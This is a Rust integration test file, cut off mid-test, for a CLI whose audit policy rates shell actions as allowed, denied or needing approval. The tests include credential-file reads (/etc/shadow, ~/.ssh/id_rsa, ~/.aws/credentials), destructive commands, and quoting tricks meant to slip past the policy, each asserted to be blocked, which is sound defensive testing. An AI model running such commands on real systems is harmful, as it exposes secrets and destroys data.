//! Integration tests for the cosh-cli binary.
//!
//! These tests exercise the compiled binary and verify:
//! - JSON output envelope structure (ok, data/error, meta fields)
//! - Exit codes (0 for success, 1 for failure)
//! - Help text availability
//! - Error handling when daemon is unavailable

use std::io::{Read, Write};
use std::os::unix::net::UnixListener;
use std::path::Path;
use std::process::{Command, Output};
use std::thread;
use std::time::{Duration, Instant};

/// Get the path to the compiled cosh-cli binary.
fn cosh_bin() -> Command {
    Command::new(env!("CARGO_BIN_EXE_cosh-cli"))
}

fn spawn_checkpoint_response_daemon(
    payload: Vec<u8>,
) -> (tempfile::TempDir, String, thread::JoinHandle<()>) {
    let dir = tempfile::tempdir().unwrap();
    let socket_path = dir.path().join("ws-ckpt.sock");
    let listener = UnixListener::bind(&socket_path).unwrap();
    listener.set_nonblocking(true).unwrap();
    let handle = thread::spawn(move || {
        let deadline = Instant::now() + Duration::from_secs(5);
        let (mut stream, _) = loop {
            match listener.accept() {
                Ok(connection) => break connection,
                Err(error) if error.kind() == std::io::ErrorKind::WouldBlock => {
                    assert!(
                        Instant::now() < deadline,
                        "timed out waiting for cosh-cli to connect to fake ws-ckpt daemon"
                    );
                    thread::sleep(Duration::from_millis(10));
                }
                Err(error) => panic!("fake ws-ckpt daemon failed to accept connection: {error}"),
            }
        };
        stream
            .set_read_timeout(Some(Duration::from_secs(5)))
            .unwrap();
        stream
            .set_write_timeout(Some(Duration::from_secs(5)))
            .unwrap();
        let mut len_buf = [0_u8; 4];
        stream.read_exact(&mut len_buf).unwrap();
        let request_len = u32::from_le_bytes(len_buf) as usize;
        let mut request = vec![0_u8; request_len];
        stream.read_exact(&mut request).unwrap();

        stream
            .write_all(&(payload.len() as u32).to_le_bytes())
            .unwrap();
        stream.write_all(&payload).unwrap();
    });

    let socket_path = socket_path.to_string_lossy().into_owned();
    (dir, socket_path, handle)
}

fn spawn_checkpoint_skipped_daemon(
    reason: &str,
) -> (tempfile::TempDir, String, thread::JoinHandle<()>) {
    let mut payload = Vec::new();
    // Zero-based wire index 11 is WsCkptResponse::CheckpointSkipped.
    payload.extend_from_slice(&11_u32.to_le_bytes());
    payload.extend_from_slice(&(reason.len() as u64).to_le_bytes());
    payload.extend_from_slice(reason.as_bytes());
    spawn_checkpoint_response_daemon(payload)
}

fn systemctl_query_available() -> bool {
    Command::new("systemctl")
        .args(["list-units", "--type=service", "--no-pager", "--no-legend"])
        .output()
        .map(|output| output.status.success())
        .unwrap_or(false)
}

/// Check whether the system package manager binary is available.
/// Returns `(binary_name, true)` if available, or `("unknown", false)` if none works.
///
/// Note: this only checks that the binary exists and responds to `--version`.
/// It does NOT verify that the package repositories are accessible. In sandboxed
/// or container environments the binary may exist but repo queries may fail —
/// tests that depend on actual repo access should check the command exit status
/// and skip gracefully rather than asserting success unconditionally.
fn pkg_manager_available() -> (&'static str, bool) {
    for (name, args) in [
        ("dnf", vec!["--version"]),
        ("apt-get", vec!["--version"]),
        ("zypper", vec!["--version"]),
        ("brew", vec!["--version"]),
    ] {
        if Command::new(name)
            .args(&args)
            .output()
            .is_ok_and(|o| o.status.success())
        {
            return (
                match name {
                    "apt-get" => "apt",
                    other => other,
                },
                true,
            );
        }
    }
    ("unknown", false)
}

fn installed_package_sample() -> Option<String> {
    let output = cosh_bin()
        .args(["pkg", "list", "--installed"])
        .output()
        .ok()?;
    if !output.status.success() {
        return None;
    }
    let json: serde_json::Value = serde_json::from_slice(&output.stdout).ok()?;
    json["data"]["packages"]
        .as_array()?
        .first()?
        .get("name")?
        .as_str()
        .map(str::to_owned)
}

/// Spawn `cosh-cli` with audit state pinned to a sandbox: redirect the log,
/// version 1 store, isolate user policy discovery, and clear explicit policy.
/// Use this for audit tests so they neither read nor write the user's state.
fn cosh_bin_with_audit_sandbox(audit_log: &Path) -> Command {
    let sandbox_home = audit_log
        .parent()
        .expect("sandbox log has a parent")
        .canonicalize()
        .expect("resolve audit sandbox path");
    let audit_log = sandbox_home.join(audit_log.file_name().expect("sandbox log has a file name"));
    #[cfg(unix)]
    {
        use std::os::unix::fs::PermissionsExt;

        std::fs::set_permissions(&sandbox_home, std::fs::Permissions::from_mode(0o700))
            .expect("set private audit sandbox mode");
    }
    let mut cmd = cosh_bin();
    cmd.env("COSH_AUDIT_LOG", &audit_log);
    cmd.env("HOME", &sandbox_home);
    cmd.env("COSH_AUDIT_DIR", &sandbox_home);
    cmd.env_remove("COSH_AUDIT_POLICY");
    cmd
}

fn assert_json_object_keys(value: &serde_json::Value, expected: &[&str]) {
    let mut actual: Vec<&str> = value
        .as_object()
        .expect("expected JSON object")
        .keys()
        .map(String::as_str)
        .collect();
    actual.sort_unstable();
    let mut expected = expected.to_vec();
    expected.sort_unstable();
    assert_eq!(actual, expected);
}

fn assert_audit_success(output: &Output) -> serde_json::Value {
    assert_eq!(output.status.code(), Some(0));
    let json: serde_json::Value = serde_json::from_slice(&output.stdout).unwrap();
    assert_json_object_keys(&json, &["ok", "data", "meta"]);
    assert_eq!(json["ok"], true);
    assert!(json["data"].is_object());

    let meta = &json["meta"];
    assert_json_object_keys(meta, &["subsystem", "duration_ms", "distro", "dry_run"]);
    assert_eq!(meta["subsystem"], "audit");
    assert!(meta["duration_ms"].is_u64());
    assert!(meta["distro"].is_string());
    assert_eq!(meta["dry_run"], false);
    json
}

fn assert_audit_failure(output: &Output) -> serde_json::Value {
    assert_eq!(output.status.code(), Some(1));
    let json: serde_json::Value = serde_json::from_slice(&output.stdout).unwrap();
    assert_json_object_keys(&json, &["ok", "error", "meta"]);
    assert_eq!(json["ok"], false);
    assert_json_object_keys(
        &json["error"],
        &[
            "code",
            "message",
            "recoverable",
            "hint",
            "subsystem",
            "details",
        ],
    );

    let meta = &json["meta"];
    assert_json_object_keys(meta, &["subsystem", "duration_ms", "distro", "dry_run"]);
    assert_eq!(meta["subsystem"], "audit");
    assert!(meta["duration_ms"].is_u64());
    assert!(meta["distro"].is_string());
    assert_eq!(meta["dry_run"], false);
    json
}

fn record_audit_command(audit_log: &Path, session: &str, command: &str) {
    let output = cosh_bin_with_audit_sandbox(audit_log)
        .env("COSH_SESSION_ID", session)
        .args(["audit", "check", "--action", command])
        .output()
        .unwrap();
    let json = assert_audit_success(&output);
    assert_json_object_keys(
        &json["data"],
        &["outcome", "reason", "matched_rule", "policy_version"],
    );
}

fn assert_audit_log_subjects(audit_log: &Path, args: &[&str], expected: &[&str]) {
    let output = cosh_bin_with_audit_sandbox(audit_log)
        .args(["audit", "log"])
        .args(args)
        .output()
        .unwrap();
    let json = assert_audit_success(&output);
    assert_json_object_keys(&json["data"], &["entries", "total"]);
    assert_eq!(json["data"]["total"], expected.len());
    let subjects: Vec<&str> = json["data"]["entries"]
        .as_array()
        .unwrap()
        .iter()
        .map(|entry| entry["subject"]["name"].as_str().unwrap())
        .collect();
    assert_eq!(subjects, expected);
}

fn audit_event_count(audit_log: &Path) -> usize {
    let output = cosh_bin_with_audit_sandbox(audit_log)
        .args(["audit", "log"])
        .output()
        .unwrap();
    let json = assert_audit_success(&output);
    json["data"]["total"].as_u64().unwrap() as usize
}

// --- Help / Version ---

#[test]
fn test_help_output() {
    let output = cosh_bin().arg("--help").output().unwrap();
    assert!(output.status.success());
    let stdout = String::from_utf8_lossy(&output.stdout);
    assert!(stdout.contains("Computable Operating System Harness"));
    assert!(stdout.contains("pkg"));
    assert!(stdout.contains("svc"));
    assert!(stdout.contains("checkpoint"));
    assert!(stdout.contains("audit"));
}

#[test]
fn test_version_output() {
    let output = cosh_bin().arg("--version").output().unwrap();
    assert!(output.status.success());
    let stdout = String::from_utf8_lossy(&output.stdout);
    assert!(stdout.contains("cosh-cli"));
}

#[test]
fn test_pkg_help() {
    let output = cosh_bin().args(["pkg", "--help"]).output().unwrap();
    assert!(output.status.success());
    let stdout = String::from_utf8_lossy(&output.stdout);
    assert!(stdout.contains("install"));
    assert!(stdout.contains("remove"));
    assert!(stdout.contains("search"));
    assert!(stdout.contains("list"));
}

#[test]
fn test_pkg_search_help_explains_backend_matching() {
    let output = cosh_bin()
        .args(["pkg", "search", "--help"])
        .output()
        .unwrap();
    assert!(output.status.success());
    let stdout = String::from_utf8_lossy(&output.stdout);
    assert!(stdout.contains("apt and dnf match the whole package name"));
    assert!(stdout.contains("'bash*'"));
    assert!(stdout.contains("'*bash*'"));
}

#[test]
fn test_pkg_list_help() {
    let output = cosh_bin().args(["pkg", "list", "--help"]).output().unwrap();
    assert!(output.status.success());
    let stdout = String::from_utf8_lossy(&output.stdout);
    assert!(stdout.contains("List installed packages"));
    assert!(stdout.contains("--installed"));
    assert!(stdout.contains("already the default"));
    assert!(stdout.contains("use `search`"));
}

#[test]
fn test_pkg_list_default_matches_installed_flag() {
    use cosh_platform::detect::{Distro, PkgManager};

    if matches!(Distro::detect().pkg_manager(), PkgManager::Unknown) {
        eprintln!("skipping: package-list fixtures require a supported distro");
        return;
    }
    let packages = |installed: bool| -> Vec<(String, String)> {
        let output = pkg_list_with_backend_fixture(pkg_list_fixture_row(), "", 0, installed);
        let json: serde_json::Value = serde_json::from_slice(&output.stdout).unwrap();
        assert_eq!(
            output.status.code(),
            Some(0),
            "installed={installed}: {json}"
        );
        assert_eq!(json["ok"], true, "installed={installed}: {json}");
        json["data"]["packages"]
            .as_array()
            .unwrap()
            .iter()
            .map(|package| {
                (
                    package["name"].as_str().unwrap().to_string(),
                    package["version"].as_str().unwrap().to_string(),
                )
            })
            .collect()
    };

    let expected = vec![("demo".to_string(), "1.2.3".to_string())];
    assert_eq!(packages(false), expected);
    assert_eq!(packages(true), expected);
}

#[test]
fn test_svc_help() {
    let output = cosh_bin().args(["svc", "--help"]).output().unwrap();
    assert!(output.status.success());
    let stdout = String::from_utf8_lossy(&output.stdout);
    assert!(stdout.contains("status"));
    assert!(stdout.contains("start"));
    assert!(stdout.contains("stop"));
    assert!(stdout.contains("list"));
}

#[test]
fn test_checkpoint_help() {
    let output = cosh_bin().args(["checkpoint", "--help"]).output().unwrap();
    assert!(output.status.success());
    let stdout = String::from_utf8_lossy(&output.stdout);
    assert!(stdout.contains("create"));
    assert!(stdout.contains("list"));
    assert!(stdout.contains("restore"));
    assert!(stdout.contains("status"));
    assert!(stdout.contains("delete"));
    assert!(stdout.contains("diff"));
    assert!(stdout.contains("cleanup"));
    assert!(stdout.contains("init"));
    assert!(stdout.contains("recover"));
}

#[test]
fn test_audit_help() {
    let output = cosh_bin().args(["audit", "--help"]).output().unwrap();
    assert!(output.status.success());
    let stdout = String::from_utf8_lossy(&output.stdout);
    assert!(stdout.contains("check"));
    assert!(stdout.contains("log"));
    assert!(stdout.contains("policy"));
}

// --- audit check: malformed input hint ---

#[test]
fn test_audit_check_without_action_hints_at_cosh_cli_help() {
    let sandbox = tempfile::tempdir().unwrap();
    let audit_log = sandbox.path().join("audit.jsonl");
    let output = cosh_bin_with_audit_sandbox(&audit_log)
        .args(["audit", "check"])
        .output()
        .unwrap();
    let json = assert_audit_failure(&output);
    assert_eq!(json["error"]["code"], "AuditActionMalformed");
    assert_eq!(
        json["error"]["hint"],
        "see `cosh-cli audit check --help` for valid argument combinations"
    );
}

// --- audit check: envelope shape & decision payload ---

/// Write `count` version 1 policy decisions, one millisecond apart, spread
/// round-robin over `segments` private segments of the sandbox store, so
/// consecutive decisions sit in different files. Returns their
/// `occurred_at` stamps oldest first.
fn write_policy_decision_segments(sandbox: &Path, count: usize, segments: usize) -> Vec<String> {
    use std::os::unix::fs::{DirBuilderExt, OpenOptionsExt};

    let day = sandbox.join("v1/segments/2026-12-01");
    std::fs::DirBuilder::new()
        .recursive(true)
        .mode(0o700)
        .create(&day)
        .unwrap();
    let mut files = (0..segments)
        .map(|segment| {
            std::fs::OpenOptions::new()
                .write(true)
                .create_new(true)
                .mode(0o600)
                .open(day.join(format!("cosh-cli-1796083200000-{segment}-page.jsonl")))
                .unwrap()
        })
        .collect::<Vec<_>>();
    let mut stamps = Vec::with_capacity(count);
    for index in 0..count {
        let millis = index % 1000;
        let seconds = index / 1000;
        let stamp = format!("2026-12-01T00:00:{seconds:02}.{millis:03}Z");
        let record = serde_json::json!({
            "schema": "cosh.audit.event",
            "schema_version": 1,
            "event_id": format!("00000000-0000-4000-8000-{index:012}"),
            "event_type": "policy.decision",
            "occurred_at": stamp,
            "observed_at": stamp,
            "sequence": index / segments,
            "component": {"name": "cosh-cli", "version": "0.31.0"},
            "identity": {},
            "actor": {"kind": "user", "uid": 1000, "euid": 1000},
            "outcome": {"status": "allowed", "retryable": false},
            "subject": {"kind": "policy_action", "name": "status"},
            "data": {"decision": "allow", "reason_code": "matched_rule"},
            "redaction": {"policy_version": "audit-redaction-v1", "status": "clean"}
        });
        writeln!(files[index % segments], "{record}").unwrap();
        stamps.push(stamp);
    }
    stamps
}

fn audit_log_stamps(output: &std::process::Output) -> Vec<String> {
    assert_audit_success(output)["data"]["entries"]
        .as_array()
        .unwrap()
        .iter()
        .map(|entry| entry["occurred_at"].as_str().unwrap().to_string())
        .collect()
}

#[test]
fn test_audit_log_reads_past_the_first_thousand_decisions() {
    for segments in [1, 3] {
        let dir = tempfile::tempdir().unwrap();
        let log = dir.path().join("audit.log");
        // Resolve the sandbox (and set its private mode) before seeding it.
        let _ = cosh_bin_with_audit_sandbox(&log);
        let stamps =
            write_policy_decision_segments(&dir.path().canonicalize().unwrap(), 1205, segments);

        let output = cosh_bin_with_audit_sandbox(&log)
            .args(["audit", "log", "--limit", "3"])
            .output()
            .unwrap();
        let expected: Vec<String> = stamps.iter().rev().take(3).cloned().collect();
        assert_eq!(
            audit_log_stamps(&output),
            expected,
            "--limit must return the most recent decisions ({segments} segments)"
        );

        let output = cosh_bin_with_audit_sandbox(&log)
            .args(["audit", "log"])
            .output()
            .unwrap();
        assert_eq!(
            audit_log_stamps(&output),
            stamps,
            "the unlimited listing must hold every decision, oldest first ({segments} segments)"
        );
    }
}

#[test]
fn test_audit_check_returns_deny_decision_for_rm() {
    let dir = tempfile::tempdir().unwrap();
    let log = dir.path().join("audit.log");
    let output = cosh_bin_with_audit_sandbox(&log)
        .args(["audit", "check", "--action", "rm -rf /tmp/test"])
        .output()
        .unwrap();

    assert!(
        output.status.success(),
        "audit check should not fail-fast on a Deny decision"
    );
    let json: serde_json::Value = serde_json::from_slice(&output.stdout).unwrap();

    assert_eq!(json["ok"], true);
    assert!(json["error"].is_null() || json.get("error").is_none());

    let meta = &json["meta"];
    assert_eq!(meta["subsystem"], "audit");
    assert_eq!(meta["dry_run"], false);
    assert!(meta["duration_ms"].is_u64());

    let data = &json["data"];
    assert_eq!(data["outcome"], "Deny");
    assert_eq!(data["matched_rule"], "shell-deny-destructive");
    assert!(data["policy_version"]
        .as_str()
        .unwrap()
        .starts_with("builtin-balanced@"));
}

#[test]
fn test_audit_check_structured_input_pkg_install_is_require_approval() {
    let dir = tempfile::tempdir().unwrap();
    let log = dir.path().join("audit.log");
    let output = cosh_bin_with_audit_sandbox(&log)
        .args([
            "audit",
            "check",
            "--subsystem",
            "pkg",
            "--operation",
            "install",
            "--target",
            "nginx",
        ])
        .output()
        .unwrap();
    assert!(output.status.success());
    let json: serde_json::Value = serde_json::from_slice(&output.stdout).unwrap();
    assert_eq!(json["ok"], true);
    assert_eq!(json["data"]["outcome"], "RequireApproval");
    assert_eq!(json["data"]["matched_rule"], "pkg-mutating-approval");
}

#[test]
fn test_audit_check_pkg_search_is_allow() {
    let dir = tempfile::tempdir().unwrap();
    let log = dir.path().join("audit.log");
    let output = cosh_bin_with_audit_sandbox(&log)
        .args([
            "audit",
            "check",
            "--subsystem",
            "pkg",
            "--operation",
            "search",
        ])
        .output()
        .unwrap();
    let json: serde_json::Value = serde_json::from_slice(&output.stdout).unwrap();
    assert_eq!(json["data"]["outcome"], "Allow");
    assert_eq!(json["data"]["matched_rule"], "pkg-readonly-allow");
}

#[test]
fn test_audit_check_structured_shell_target_sensitive_paths_require_approval() {
    let dir = tempfile::tempdir().unwrap();
    let log = dir.path().join("audit.log");

    // Baseline raw action string matches sensitive-path guard.
    let raw_output = cosh_bin_with_audit_sandbox(&log)
        .args(["audit", "check", "--action-string", "cat /etc/passwd"])
        .output()
        .unwrap();
    let raw_json = assert_audit_success(&raw_output);
    assert_eq!(raw_json["data"]["outcome"], "RequireApproval");
    assert_eq!(
        raw_json["data"]["matched_rule"],
        "shell-sensitive-system-files"
    );

    // Equivalent structured invocations carrying the sensitive path in --target
    // must match the same guard rather than falling through to Allow.
    for (operation, target, expected_rule) in [
        ("cat", "/etc/passwd", "shell-sensitive-system-files"),
        ("cat", "/etc/shadow", "shell-sensitive-system-files"),
        ("head", "/etc/sudoers", "shell-sensitive-system-files"),
        ("cat", "/etc/sudoers.d/admin", "shell-sensitive-sudoersd"),
        ("cat", "/proc/self/environ", "shell-sensitive-proc-self"),
        ("cat", "~/.ssh/id_rsa", "shell-sensitive-ssh-tilde"),
        (
            "cat",
            "~/.aws/credentials",
            "shell-sensitive-aws-credentials",
        ),
        ("cat", "//etc/./passwd", "shell-sensitive-system-files"),
    ] {
        let output = cosh_bin_with_audit_sandbox(&log)
            .args([
                "audit",
                "check",
                "--subsystem",
                "shell",
                "--operation",
                operation,
                "--target",
                target,
            ])
            .output()
            .unwrap();
        let json = assert_audit_success(&output);
        assert_eq!(
            json["data"]["outcome"], "RequireApproval",
            "structured {operation} --target {target} returned: {json}"
        );
        assert_eq!(
            json["data"]["matched_rule"], expected_rule,
            "structured {operation} --target {target} matched unexpected rule: {json}"
        );
    }

    // Destructive shell flags passed via --target must also match arg-based deny rules.
    for (operation, target_flag, expected_rule) in [
        ("find", "--target=-delete", "shell-deny-find-destructive"),
        ("sed", "--target=-i", "shell-deny-sed-inplace-short"),
        (
            "git",
            "--target=--exec-path=/tmp/evil",
            "shell-deny-git-dangerous-flags-eq",
        ),
    ] {
        let output = cosh_bin_with_audit_sandbox(&log)
            .args([
                "audit",
                "check",
                "--subsystem",
                "shell",
                "--operation",
                operation,
                target_flag,
            ])
            .output()
            .unwrap();
        let json = assert_audit_success(&output);
        assert_eq!(
            json["data"]["outcome"], "Deny",
            "structured {operation} {target_flag} returned: {json}"
        );
        assert_eq!(json["data"]["matched_rule"], expected_rule);
    }
}

#[test]
fn test_audit_check_structured_shell_target_non_sensitive_still_allowed() {
    let dir = tempfile::tempdir().unwrap();
    let log = dir.path().join("audit.log");

    for (operation, target, expected_rule) in [
        ("cat", "/etc/hosts", "shell-allow-readonly-singletons"),
        ("cat", "/tmp/test.txt", "shell-allow-readonly-singletons"),
        ("git", "stash", "shell-allow-git-readonly"),
    ] {
        let output = cosh_bin_with_audit_sandbox(&log)
            .args([
                "audit",
                "check",
                "--subsystem",
                "shell",
                "--operation",
                operation,
                "--target",
                target,
            ])
            .output()
            .unwrap();
        let json = assert_audit_success(&output);
        assert_eq!(
            json["data"]["outcome"], "Allow",
            "structured {operation} --target {target} returned: {json}"
        );
        assert_eq!(json["data"]["matched_rule"], expected_rule);
    }
}

#[test]
fn test_audit_check_structured_shell_target_combined_with_arg_key() {
    let dir = tempfile::tempdir().unwrap();
    let log = dir.path().join("audit.log");

    let cases: &[(&[&str], &str, &str)] = &[
        (
            &[
                "audit",
                "check",
                "--subsystem",
                "shell",
                "--operation",
                "cat",
                "--target",
                "/etc/passwd",
                "--arg-key=-n",
                "--arg-value",
                "",
            ],
            "RequireApproval",
            "shell-sensitive-system-files",
        ),
        (
            &[
                "audit",
                "check",
                "--subsystem",
                "shell",
                "--operation",
                "cat",
                "--target=-n",
                "--arg-key",
                "/etc/passwd",
                "--arg-value",
                "",
            ],
            "RequireApproval",
            "shell-sensitive-system-files",
        ),
        (
            &[
                "audit",
                "check",
                "--subsystem",
                "shell",
                "--operation",
                "cat",
                "--target",
                "/etc/passwd",
                "--arg-key",
                "/etc/passwd",
                "--arg-value",
                "",
            ],
            "RequireApproval",
            "shell-sensitive-system-files",
        ),
        (
            &[
                "audit",
                "check",
                "--subsystem",
                "shell",
                "--operation",
                "cat",
                "--target",
                "/etc/hosts",
                "--arg-key=-n",
                "--arg-value",
                "",
            ],
            "Allow",
            "shell-allow-readonly-singletons",
        ),
        (
            &[
                "audit",
                "check",
                "--subsystem",
                "shell",
                "--operation",
                "git",
                "--target",
                "stash",
                "--arg-key",
                "drop",
                "--arg-value",
                "",
            ],
            "Deny",
            "shell-deny-git-stash-mutating",
        ),
    ];

    for (args, expected_outcome, expected_rule) in cases {
        let output = cosh_bin_with_audit_sandbox(&log)
            .args(*args)
            .output()
            .unwrap();
        let json = assert_audit_success(&output);
        assert_eq!(
            json["data"]["outcome"], *expected_outcome,
            "args {args:?} returned: {json}"
        );
        assert_eq!(
            json["data"]["matched_rule"], *expected_rule,
            "args {args:?} matched unexpected rule: {json}"
        );
    }
}

#[test]
fn test_audit_check_quotes_and_escapes_do_not_bypass_policy() {
    let dir = tempfile::tempdir().unwrap();
    let log = dir.path().join("audit.log");

    for action_string in [
        r#"cat "/etc/passwd""#,
        "cat '/etc/passwd'",
        r#"cat /etc/\passwd"#,
        r#"cat /etc/""passwd"#,
        r#""cat" /etc/passwd"#,
    ] {
        let output = cosh_bin_with_audit_sandbox(&log)
            .args(["audit", "check", "--action-string", action_string])
            .output()
            .unwrap();
        let json = assert_audit_success(&output);
        assert_eq!(
            json["data"]["outcome"], "RequireApproval",
            "action_string={action_string:?}"
        );
        assert_eq!(
            json["data"]["matched_rule"], "shell-sensitive-system-files",
            "action_string={action_string:?}"
        );
    }

    for action_string in [
        r#"find . "-delete""#,
        "find . '-delete'",
        r#"find . \-delete"#,
        r#"find . -de""lete"#,
        r#"""find . -delete"#,
    ] {
        let output = cosh_bin_with_audit_sandbox(&log)
            .args(["audit", "check", "--action-string", action_string])
            .output()
            .unwrap();
        let json = assert_audit_success(&output);
        assert_eq!(
            json["data"]["outcome"], "Deny",
            "action_string={action_string:?}"
        );
        assert_eq!(
            json["data"]["matched_rule"], "shell-deny-find-destructive",
            "action_string={action_string:?}"
        );
    }

    // Malformed / unclosed quoting and dangling escapes must fail closed (Deny).
    for action_string in [
        r#"cat "/etc/passwd"#,
        "cat '/etc/passwd",
        r#"cat /etc/passwd\"#,
        r#""""#,
    ] {
        let output = cosh_bin_with_audit_sandbox(&log)
            .args(["audit", "check", "--action-string", action_string])
            .output()
            .unwrap();
        let json = assert_audit_success(&output);
        assert_eq!(
            json["data"]["outcome"], "Deny",
            "malformed action_string={action_string:?}"
        );
        assert!(
            json["data"]["matched_rule"].is_null(),
            "malformed action_string={action_string:?}"
        );
    }

    // Benign quoted arguments with spaces remain allowed.
    for action_string in [r#"cat "/tmp/my file.txt""#, r#"find . -name "*.rs""#] {
        let output = cosh_bin_with_audit_sandbox(&log)
            .args(["audit", "check", "--action-string", action_string])
            .output()
            .unwrap();
        let json = assert_audit_success(&output);
        assert_eq!(
            json["data"]["outcome"], "Allow",
            "benign action_string={action_string:?}"
        );
        assert_eq!(
            json["data"]["matched_rule"], "shell-allow-readonly-singletons",
            "benign action_string={action_string:?}"
        );
    }

    // `audit policy explain` shares the same parser and exposes canonicalized tokens.
    let explain = cosh_bin_with_audit_sandbox(&log)
        .args(["audit", "policy", "explain", r#"cat "/etc/passwd""#])
        .output()
        .unwrap();
    let explain_json = assert_audit_success(&explain);
    assert_eq!(explain_json["data"]["action"]["target"], "/etc/passwd");
    assert_eq!(
        explain_json["data"]["decision"]["outcome"],
        "RequireApproval"
    );
    assert_eq!(
        explain_json["data"]["decision"]["matched_rule"],
        "shell-sensitive-system-files"
    );
}

#[test]
fn test_audit_check_allows_allow_when_v1_storage_is_unavailable() {
    let dir = tempfile::tempdir().unwrap();
    let log = dir.path().join("audit.log");
    // Point the v1 storage root at a regular file so record_to_log fails.
    let unavailable_root = dir.path().join("not-a-directory");
    std::fs::write(&unavailable_root, []).unwrap();

    let output = cosh_bin_with_audit_sandbox(&log)
        .env("COSH_AUDIT_DIR", unavailable_root)
        .args(["audit", "check", "--action-string", "echo hello"])
        .output()
        .unwrap();

    let json = assert_audit_success(&output);
    assert_eq!(json["data"]["outcome"], "Allow");
    assert_eq!(
        json["data"]["matched_rule"],
        "shell-allow-readonly-singletons"
    );
}

#[test]
fn test_audit_check_fails_closed_when_required_storage_is_unavailable() {
    let dir = tempfile::tempdir().unwrap();
    let log = dir.path().join("audit.log");
    let config_dir = dir.path().join(".copilot-shell");
    std::fs::create_dir(&config_dir).unwrap();
    std::fs::write(
        config_dir.join("config.toml"),
        "[audit]\nmode = \"required\"\n",
    )
    .unwrap();
    let unavailable_root = dir.path().join("not-a-directory");
    std::fs::write(&unavailable_root, []).unwrap();

    let output = cosh_bin_with_audit_sandbox(&log)
        .env("COSH_AUDIT_DIR", unavailable_root)
        .args(["audit", "check", "--action-string", "echo hello"])
        .output()
        .unwrap();

    let json = assert_audit_failure(&output);
    assert_eq!(json["error"]["code"], "AuditUnavailable");
    assert_eq!(json["error"]["details"]["decision"]["outcome"], "Allow");
}

#[test]
fn test_audit_check_fails_closed_for_non_allow_when_storage_is_unavailable() {
    let dir = tempfile::tempdir().unwrap();
    let log = dir.path().join("audit.log");
    let unavailable_root = dir.path().join("not-a-directory");
    std::fs::write(&unavailable_root, []).unwrap();

    let output = cosh_bin_with_audit_sandbox(&log)
        .env("COSH_AUDIT_DIR", unavailable_root)
        .args(["audit", "check", "--action-string", "touch /tmp/test"])
        .output()
        .unwrap();

    let json = assert_audit_failure(&output);
    assert_eq!(json["error"]["code"], "AuditUnavailable");
    assert_eq!(
        json["error"]["details"]["decision"]["outcome"],
        "RequireApproval"
    );
}

#[test]
fn test_audit_check_rejects_action_string_combined_with_structured_fields() {
    let dir = tempfile::tempdir().unwrap();
    let log = dir.path().join("audit.log");
    let cases: &[&[&str]] = &[
        &[
            "audit",
            "check",
            "--action-string",
            "ls -la",
            "--subsystem",
            "pkg",
            "--operation",
            "install",
        ],
        &[
            "audit",
            "check",
            "--action-string",
            "ls -la",
            "--subsystem",
            "shell",
            "--operation",
            "grep",
            "--arg-key=-f",
            "--arg-value=/etc/passwd",
        ],
    ];

    for args in cases {
        let output = cosh_bin_with_audit_sandbox(&log)
            .args(*args)
            .output()
            .unwrap();
        let json = assert_audit_failure(&output);
        assert_eq!(json["error"]["code"], "AuditActionMalformed");
        assert_eq!(
            json["error"]["message"].as_str().unwrap(),
            "--action-string cannot be combined with structured action arguments \
             (--subsystem, --operation, --target, --arg-key, --arg-value)"
        );
    }
}

#[test]
fn test_audit_check_missing_required_flags_is_403() {
    let dir = tempfile::tempdir().unwrap();
    let log = dir.path().join("audit.log");
    let cases: &[&[&str]] = &[
        &["audit", "check"],
        &["audit", "check", "--operation", "search"],
        &["audit", "check", "--subsystem", "pkg"],
    ];

    for args in cases {
        let output = cosh_bin_with_audit_sandbox(&log)
            .args(*args)
            .output()
            .unwrap();
        let json = assert_audit_failure(&output);
        assert_eq!(json["error"]["code"], "AuditActionMalformed");
        assert_eq!(json["error"]["recoverable"], false);
        assert_eq!(json["error"]["subsystem"], "audit");
        assert!(json["error"]["message"].is_string());
        assert!(json["error"]["hint"].is_string());
        assert!(json["error"]["details"].is_null());
    }
}

#[test]
fn test_audit_trace_rejects_inverted_time_range() {
    let dir = tempfile::tempdir().unwrap();
    let log = dir.path().join("audit.log");
    for subcommand in [&["audit", "events"][..], &["audit", "trace", "someid"][..]] {
        let output = cosh_bin_with_audit_sandbox(&log)
            .args(subcommand)
            .args([
                "--since",
                "2020-01-01T00:00:00Z",
                "--until",
                "2000-01-01T00:00:00Z",
            ])
            .output()
            .unwrap();
        let json = assert_audit_failure(&output);
        assert_eq!(json["error"]["code"], "InvalidInput", "{subcommand:?}");
    }
}

// --- audit log: envelope ---

#[test]
fn test_audit_log_starts_empty_and_grows_with_check() {
    let dir = tempfile::tempdir().unwrap();
    let log = dir.path().join("audit.log");

    // Empty log: 0 entries.
    let output = cosh_bin_with_audit_sandbox(&log)
        .args(["audit", "log"])
        .output()
        .unwrap();
    assert!(output.status.success());
    let json: serde_json::Value = serde_json::from_slice(&output.stdout).unwrap();
    assert_eq!(json["ok"], true);
    assert_eq!(json["data"]["total"], 0);
    assert!(json["data"]["entries"].as_array().unwrap().is_empty());
    // No stub warning anymore — the subsystem is real.
    assert!(json["meta"].get("warning").is_none() || json["meta"]["warning"].is_null());

    // Run a check, then expect 1 entry.
    let _ = cosh_bin_with_audit_sandbox(&log)
        .args([
            "audit",
            "check",
            "--subsystem",
            "pkg",
            "--operation",
            "search",
        ])
        .output()
        .unwrap();
    let output = cosh_bin_with_audit_sandbox(&log)
        .args(["audit", "log"])
        .output()
        .unwrap();
    let json: serde_json::Value = serde_json::from_slice(&output.stdout).unwrap();
    assert_eq!(json["data"]["total"], 1);
    let entries = json["data"]["entries"].as_array().unwrap();
    assert_eq!(entries[0]["subject"]["name"], "search");
    assert_eq!(entries[0]["outcome"]["status"], "allowed");
}

#[test]
fn test_audit_operational_commands_use_bounded_json_envelopes() {
    let directory = tempfile::tempdir().unwrap();
    let legacy_log = directory.path().join("audit.log");

    let check = cosh_bin_with_audit_sandbox(&legacy_log)
        .args([
            "audit",
            "check",
            "--subsystem",
            "pkg",
            "--operation",
            "search",
        ])
        .output()
        .unwrap();
    assert!(check.status.success());

    let events = cosh_bin_with_audit_sandbox(&legacy_log)
        .args([
            "audit",
            "events",
            "--event",
            "policy.decision",
            "--limit",
            "10",
        ])
        .output()
        .unwrap();
    assert!(events.status.success());
    let events_json: serde_json::Value = serde_json::from_slice(&events.stdout).unwrap();
    let returned = events_json["data"]["events"].as_array().unwrap();
    assert_eq!(returned.len(), 1);
    let event_id = returned[0]["event"]["event_id"].as_str().unwrap();

    let trace = cosh_bin_with_audit_sandbox(&legacy_log)
        .args(["audit", "trace", event_id])
        .output()
        .unwrap();
